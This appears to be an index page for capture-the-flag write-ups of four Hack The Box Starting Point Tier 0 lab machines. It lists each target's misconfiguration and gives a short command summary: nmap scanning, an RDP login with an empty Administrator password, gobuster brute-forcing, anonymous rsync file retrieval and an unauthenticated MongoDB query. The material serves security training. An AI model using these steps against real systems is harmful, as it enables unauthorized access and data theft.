# Starting Point — Tier 0

> 🌐 **Full consolidated web walkthrough:** [imagitech.online/writeups/hackthebox/starting-point-tier-0](https://imagitech.online/writeups/hackthebox/starting-point-tier-0)

## Overview

| Machine | Target Service | Key Technique / Misconfiguration |
|---|---|---|
| **Explosion** | RDP (`3389/tcp`) | Default Administrator account with an empty password |
| **Preignition** | HTTP (`80/tcp`) | Web directory brute-forcing with Gobuster & default admin credentials |
| **Mongod** | MongoDB (`27017/tcp`) | Unauthenticated NoSQL database dump using Python / PyMongo |
| **Synced** | Rsync (`873/tcp`) | Anonymous Rsync daemon module enumeration and file retrieval |

---

## Machines in this Tier

- [Explosion](./explosion.md)
- [Preignition](./preignition.md)
- [Mongod](./mongod.md)
- [Synced](./synced.md)

---

## Key Takeaways & Commands Summary

```bash
# Service & version scanning
nmap -sV -sC <TARGET_IP>

# RDP connection with empty password
xfreerdp /v:<TARGET_IP> /u:Administrator /p:'' /cert:ignore

# Web directory brute-forcing
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt -x php,html,txt

# Rsync module discovery & file download
rsync --list-only <TARGET_IP>::
rsync -avzP <TARGET_IP>::public/flag.txt .

# Quick Python NoSQL probe
python3 -c "import pymongo; c=pymongo.MongoClient('mongodb://<TARGET_IP>:27017/'); print(c.list_database_names())"
```
